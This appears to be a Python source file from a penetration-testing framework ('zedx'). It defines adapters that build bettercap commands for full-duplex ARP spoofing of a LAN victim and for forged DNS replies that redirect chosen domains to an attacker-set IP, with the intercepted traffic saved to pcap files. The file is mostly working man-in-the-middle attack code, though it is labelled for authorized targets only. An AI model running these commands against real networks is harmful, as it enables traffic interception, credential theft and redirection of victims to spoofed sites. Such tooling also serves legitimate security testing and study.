"""zedx MITM spoofing adapters: ARP poisoning and DNS poisoning via bettercap."""
from core.base import Adapter, Param, Command
import os
import re

DATA = os.environ.get("ZEDX_DATA", "/data")


def _bool(v):
    """Normalize a checkbox value to bettercap's 'true'/'false'."""
    if isinstance(v, str):
        return "true" if v.strip().lower() in ("1", "true", "on", "yes") else "false"
    return "true" if v else "false"


def _safe(s):
    """Filesystem-safe token from a user value (for pcap filenames)."""
    return re.sub(r"[^A-Za-z0-9._-]+", "_", str(s)) or "target"


class ArpPoison(Adapter):
    key = "mitm.arp"
    name = "ARP Poisoning"
    category = "MITM"
    tool = "bettercap"
    description = ("Full-duplex ARP spoof a target on the LAN with bettercap to sit "
                   "between it and the gateway (authorized targets only)")
    needs_interface = False
    needs_monitor = False
    needs_root = True
    dangerous = True

    def params(self):
        return [
            Param("iface_lan", "LAN interface", default="eth0",
                  placeholder="eth0",
                  help="Wired or managed wlan on the target LAN (not a monitor iface)"),
            Param("target", "Target IP", required=True,
                  placeholder="192.168.1.50",
                  help="Victim host IP (comma-separated list allowed)"),
            Param("fullduplex", "Full-duplex", "checkbox", default=True,
                  help="Also poison the gateway so both directions flow through you"),
        ]

    def build(self, p, iface):
        lan = p.get("iface_lan", "eth0")
        target = self._req(p, "target")
        fd = _bool(p.get("fullduplex", True))
        pcap = os.path.join(DATA, "arp_%s.pcap" % _safe(target))
        evl = ("set arp.spoof.targets %s; "
               "set arp.spoof.fullduplex %s; "
               "set net.sniff.output %s; "
               "arp.spoof on; net.sniff on") % (target, fd, pcap)
        argv = ["bettercap", "-iface", lan, "-eval", evl]
        return Command(argv=argv, needs_root=True, artifact=pcap)

    def parse(self, line):
        m = re.search(r"arp\.spoof.*?(\d+\.\d+\.\d+\.\d+)", line.strip(), re.I)
        return {"type": "arp_spoof", "ip": m.group(1)} if m else None


class DnsPoison(Adapter):
    key = "mitm.dns"
    name = "DNS Poisoning"
    category = "MITM"
    tool = "bettercap"
    description = ("Forge DNS replies for chosen domains on top of an ARP spoof with "
                   "bettercap, redirecting the victim to your IP (authorized targets only)")
    needs_interface = False
    needs_monitor = False
    needs_root = True
    dangerous = True

    def params(self):
        return [
            Param("iface_lan", "LAN interface", default="eth0",
                  placeholder="eth0",
                  help="Wired or managed wlan on the target LAN (not a monitor iface)"),
            Param("target", "Target IP", required=True,
                  placeholder="192.168.1.50",
                  help="Victim host to ARP-poison (comma-separated list allowed)"),
            Param("domains", "Domains", required=True,
                  placeholder="*.example.com,example.com",
                  help="Comma-separated domains/patterns to spoof"),
            Param("redirect_ip", "Redirect IP", required=True,
                  placeholder="192.168.1.10",
                  help="Address returned for the spoofed domains"),
        ]

    def build(self, p, iface):
        lan = p.get("iface_lan", "eth0")
        target = self._req(p, "target")
        domains = self._req(p, "domains")
        redirect = self._req(p, "redirect_ip")
        pcap = os.path.join(DATA, "dns_%s.pcap" % _safe(target))
        evl = ("set arp.spoof.targets %s; "
               "set arp.spoof.fullduplex true; "
               "set dns.spoof.domains %s; "
               "set dns.spoof.address %s; "
               "set net.sniff.output %s; "
               "arp.spoof on; dns.spoof on; net.sniff on") % (
                   target, domains, redirect, pcap)
        argv = ["bettercap", "-iface", lan, "-eval", evl]
        return Command(argv=argv, needs_root=True, artifact=pcap)

    def parse(self, line):
        m = re.search(r"dns\.spoof.*?sending.*?to\s+(\S+)", line.strip(), re.I)
        return {"type": "dns_spoof", "host": m.group(1)} if m else None
